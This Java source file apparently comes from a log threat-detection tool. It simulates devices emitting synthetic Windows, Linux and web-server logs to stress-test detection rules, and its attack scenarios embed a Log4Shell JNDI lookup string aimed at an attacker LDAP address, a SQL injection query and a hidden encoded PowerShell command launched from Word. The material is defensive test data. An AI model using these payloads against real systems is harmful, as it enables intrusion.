package ltde;

import java.time.Instant;
import java.time.ZoneOffset;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Random;

/**
 * STRESS TEST ONLY: a simulated device. Each simulated MPI process pretends to be a separate computer (SIM-001,
 * SIM-002, ...) and produces realistic log lines instead of reading real ones: Windows events (as XML, exactly like
 * wevtutil), Linux sshd/sudo lines and web-server requests. They go through the SAME parser, rules, MPI messages
 * and SOC as real logs, so the whole system is tested with 100 or more devices on one PC.
 * <p>
 * Planned attack scenarios (by device number) make every kind of detection fire: password guessing followed by a
 * successful login, password spraying, one account moving between computers, antivirus switched off followed by a
 * new service, encoded PowerShell, Log4Shell and web attacks. Live rounds add new normal lines and, now and then,
 * a new attack.
 */
final class SimCollector extends Collector {
    private static final DateTimeFormatter ISO = DateTimeFormatter.ofPattern("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'").withZone(ZoneOffset.UTC);
    private static final DateTimeFormatter WEB = DateTimeFormatter.ofPattern("dd/MMM/yyyy:HH:mm:ss Z", Locale.ENGLISH).withZone(ZoneOffset.UTC);
    /** Normal lines per simulated device in its history (spread over the last 10 days). */
    static int historyLines = Integer.getInteger("ltde.simLines", 1500);

    private final String host;
    private final int n;                       // device number
    private final boolean linux, web;
    private final Random random;
    private final List<String[]> history = new ArrayList<>();   // {epoch ms, source, line}
    private long record = 1000;
    private int liveRound;

    SimCollector(String host, int rank) {
        this.host = host;
        this.n = rank;
        this.linux = rank % 3 == 2;
        this.web = rank % 10 == 7;
        this.random = new Random(rank * 7919L);
        buildHistory();
    }

    @Override
    public List<Batch> history(int slice, int slices, int threads, boolean collector, String newerThan, String olderThan, boolean raw) {
        long from = newerThan == null ? Long.MIN_VALUE : Instant.parse(newerThan).toEpochMilli();
        long to = olderThan == null ? Long.MAX_VALUE : Instant.parse(olderThan).toEpochMilli();
        java.util.Map<String, List<String>> bySource = new java.util.LinkedHashMap<>();
        for (String[] h : history) {
            long t = Long.parseLong(h[0]);
            if (t >= from && t < to) bySource.computeIfAbsent(h[1], k -> new ArrayList<>()).add(h[2]);
        }
        List<Batch> out = new ArrayList<>();
        bySource.forEach((s, lines) -> out.add(new Batch(s, lines)));
        return out;
    }

    @Override
    public List<Batch> collectNew(int threads) {
        liveRound++;
        List<String[]> lines = new ArrayList<>();
        long now = System.currentTimeMillis();
        int count = 5 + random.nextInt(20);
        for (int i = 0; i < count; i++) normal(lines, now - random.nextInt(10_000));
        if (random.nextInt(100) < 3) attack(lines, now - 60_000, random.nextInt(4));   // now and then a new attack
        java.util.Map<String, List<String>> bySource = new java.util.LinkedHashMap<>();
        for (String[] l : lines) bySource.computeIfAbsent(l[1], k -> new ArrayList<>()).add(l[2]);
        List<Batch> out = new ArrayList<>();
        bySource.forEach((s, l) -> out.add(new Batch(s, l)));
        return out;
    }

    @Override
    public List<String> notes() {
        return List.of("simulated device (stress test)");
    }

    @Override
    public List<String> sources() {
        if (linux) return web ? List.of("auth.log", "syslog", "nginx access.log") : List.of("auth.log", "syslog");
        return web ? List.of("Application", "Defender", "Security", "Sysmon", "System", "iis access.log")
                : List.of("Application", "Defender", "Security", "Sysmon", "System");
    }

    @Override
    public Map<Long, String> render(String channel, long[] recordIds) {
        return Map.of();
    }

    // ------------------------------------------------------------------ the generated history

    private void buildHistory() {
        long now = System.currentTimeMillis();
        for (int i = 0; i < historyLines; i++) {
            // more lines in recent days, like real logs
            double age = Math.pow(random.nextDouble(), 2) * 10 * 86_400_000L;
            normal(history, now - (long) age);
        }
        long base = now - 3 * 3_600_000L;                          // scenarios happen about three hours ago
        if (n % 10 == 3) attack(history, base + n * 1000L, 0);     // password guessing that succeeds
        if (n % 20 >= 5 && n % 20 <= 7) lateral(history, base + (n % 20) * 120_000L);
        if (n % 25 == 11) attack(history, base + 600_000L, 1);     // antivirus off, then a new service
        if (n % 30 == 13) attack(history, base + 900_000L, 2);     // password spraying
        if (n % 15 == 4) attack(history, base + 1_200_000L, 3);    // encoded PowerShell / Log4Shell
    }

    /** One ordinary line: service changes, logins of the device's user, cron jobs, web requests. */
    private void normal(List<String[]> out, long t) {
        int k = random.nextInt(10);
        String user = "user" + String.format("%03d", n);
        if (linux) {
            if (k < 4) out.add(sys(t, "syslog", "systemd[1]", "Started Daily apt download activities."));
            else if (k < 6) out.add(sys(t, "syslog", "CRON[" + (1000 + k) + "]", "(root) CMD (test -x /usr/sbin/anacron)"));
            else if (k < 8) out.add(sys(t, "auth.log", "sshd[" + (2000 + k) + "]", "Accepted publickey for " + user + " from 10.77.0." + (n % 200 + 1) + " port 5" + k + "122 ssh2"));
            else out.add(sys(t, "auth.log", "sudo", "  " + user + " : TTY=pts/0 ; PWD=/home/" + user + " ; USER=root ; COMMAND=/usr/bin/apt update"));
        } else {
            if (k < 4) out.add(win(t, "System", "Service Control Manager", 7036, 4, new String[][]{{"param1", "Windows Update"}, {"param2", "running"}},
                    "The Windows Update service entered the running state."));
            else if (k < 6) out.add(win(t, "Security", "Microsoft-Windows-Security-Auditing", 4624, 0,
                    new String[][]{{"TargetUserName", user}, {"LogonType", "2"}, {"IpAddress", "-"}}, "An account was successfully logged on. Account Name: " + user));
            else if (k < 8) out.add(win(t, "Application", "Microsoft-Windows-Security-SPP", 16384, 4, new String[][]{},
                    "Successfully scheduled Software Protection service for re-start."));
            else if (k < 9) out.add(win(t, "Microsoft-Windows-Sysmon/Operational", "Microsoft-Windows-Sysmon", 1, 4,
                    new String[][]{{"Image", "C:\\Windows\\System32\\notepad.exe"}, {"CommandLine", "notepad.exe report.txt"},
                            {"ParentImage", "C:\\Windows\\explorer.exe"}, {"User", host + "\\" + user}}, "Process Create: notepad.exe"));
            else out.add(win(t, "System", "Microsoft-Windows-Kernel-General", 16, 4, new String[][]{}, "The access history in hive was cleared."));
        }
        if (web && k < 5) {
            String[] pages = {"/", "/index.html", "/products?id=" + random.nextInt(500), "/login", "/static/app.js"};
            out.add(webLine(t, "203.0.113." + (1 + random.nextInt(200)), "GET " + pages[k] + " HTTP/1.1", 200));
        }
    }

    /** Attack scenarios: 0 = password guessing that succeeds, 1 = antivirus off then new service, 2 = password spraying, 3 = encoded PowerShell / Log4Shell. */
    private void attack(List<String[]> out, long t, int kind) {
        String attacker = "198.51.100." + (n % 250 + 1);
        switch (kind) {
            case 0 -> {
                for (int i = 0; i < 12; i++) out.add(linux
                        ? sys(t + i * 4000L, "auth.log", "sshd[3" + i + "]", "Failed password for admin from " + attacker + " port 4" + i + "22 ssh2")
                        : win(t + i * 4000L, "Security", "Microsoft-Windows-Security-Auditing", 4625, 0,
                        new String[][]{{"TargetUserName", "admin"}, {"LogonType", "3"}, {"IpAddress", attacker}}, "An account failed to log on. Account Name: admin"));
                out.add(linux ? sys(t + 60_000, "auth.log", "sshd[399]", "Accepted password for admin from " + attacker + " port 4999 ssh2")
                        : win(t + 60_000, "Security", "Microsoft-Windows-Security-Auditing", 4624, 0,
                        new String[][]{{"TargetUserName", "admin"}, {"LogonType", "3"}, {"IpAddress", attacker}}, "An account was successfully logged on. Account Name: admin"));
            }
            case 1 -> {
                out.add(win(t, "Microsoft-Windows-Windows Defender/Operational", "Microsoft-Windows-Windows Defender", 5001, 3, new String[][]{},
                        "Microsoft Defender Antivirus Real-time Protection scanning for malware and other potentially unwanted software was disabled."));
                out.add(win(t + 300_000, "System", "Service Control Manager", 7045, 4,
                        new String[][]{{"ServiceName", "WinUpdHelper"}, {"ImagePath", "C:\\Users\\Public\\winupd.exe"}, {"StartType", "auto start"}},
                        "A service was installed in the system. Service Name: WinUpdHelper Service File Name: C:\\Users\\Public\\winupd.exe"));
            }
            case 2 -> {
                for (int i = 0; i < 7; i++) out.add(linux
                        ? sys(t + i * 20_000L, "auth.log", "sshd[5" + i + "]", "Failed password for invalid user staff" + i + " from 192.0.2.77 port 5" + i + "11 ssh2")
                        : win(t + i * 20_000L, "Security", "Microsoft-Windows-Security-Auditing", 4625, 0,
                        new String[][]{{"TargetUserName", "staff" + i}, {"LogonType", "3"}, {"IpAddress", "192.0.2.77"}}, "An account failed to log on. Account Name: staff" + i));
            }
            default -> {
                if (linux || web) {
                    out.add(webLine(t, attacker, "GET /api/search?q=${jndi:ldap://" + attacker + "/x} HTTP/1.1", 400));
                    out.add(webLine(t + 1000, attacker, "GET /products?id=1%27%20OR%20%271%27=%271 HTTP/1.1", 500));
                } else {
                    out.add(win(t, "Microsoft-Windows-Sysmon/Operational", "Microsoft-Windows-Sysmon", 1, 4,
                            new String[][]{{"Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
                                    {"CommandLine", "powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0A"},
                                    {"ParentImage", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"}, {"User", host + "\\user" + n}},
                            "Process Create: powershell.exe -nop -w hidden -enc ..."));
                }
            }
        }
    }

    /** svc-backup logs in over the network to devices 5, 6 and 7 (of every 20) within a few minutes. */
    private void lateral(List<String[]> out, long t) {
        if (linux) out.add(sys(t, "auth.log", "sshd[777]", "Accepted password for svc-backup from 10.77.0.250 port 50022 ssh2"));
        else out.add(win(t, "Security", "Microsoft-Windows-Security-Auditing", 4624, 0,
                new String[][]{{"TargetUserName", "svc-backup"}, {"LogonType", "3"}, {"IpAddress", "10.77.0.250"}},
                "An account was successfully logged on. Account Name: svc-backup Logon Type: 3"));
    }

    // ------------------------------------------------------------------ line builders

    private String[] win(long t, String channel, String provider, int id, int level, String[][] data, String message) {
        StringBuilder x = new StringBuilder("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='")
                .append(provider).append("'/><EventID>").append(id).append("</EventID><Level>").append(level)
                .append("</Level><TimeCreated SystemTime='").append(ISO.format(Instant.ofEpochMilli(t))).append("'/><EventRecordID>")
                .append(record++).append("</EventRecordID><Channel>").append(channel).append("</Channel><Computer>").append(host)
                .append("</Computer></System><EventData>");
        for (String[] d : data) x.append("<Data Name='").append(d[0]).append("'>").append(esc(d[1])).append("</Data>");
        x.append("</EventData><RenderingInfo Culture='en-US'><Message>").append(esc(message)).append("</Message></RenderingInfo></Event>");
        String source = channel.contains("Defender") ? "Defender" : channel.contains("Sysmon") ? "Sysmon" : channel;
        return new String[]{String.valueOf(t), source, x.toString()};
    }

    private String[] sys(long t, String file, String program, String message) {
        return new String[]{String.valueOf(t), file, ISO.format(Instant.ofEpochMilli(t)).replace("Z", "+00:00") + " " + host + " " + program + ": " + message};
    }

    private String[] webLine(long t, String ip, String request, int status) {
        return new String[]{String.valueOf(t), linux ? "nginx access.log" : "iis access.log",
                ip + " - - [" + WEB.format(Instant.ofEpochMilli(t)) + "] \"" + request + "\" " + status + " " + (200 + random.nextInt(4000))
                        + " \"-\" \"Mozilla/5.0\""};
    }

    private static String esc(String s) {
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace("'", "&apos;");
    }
}
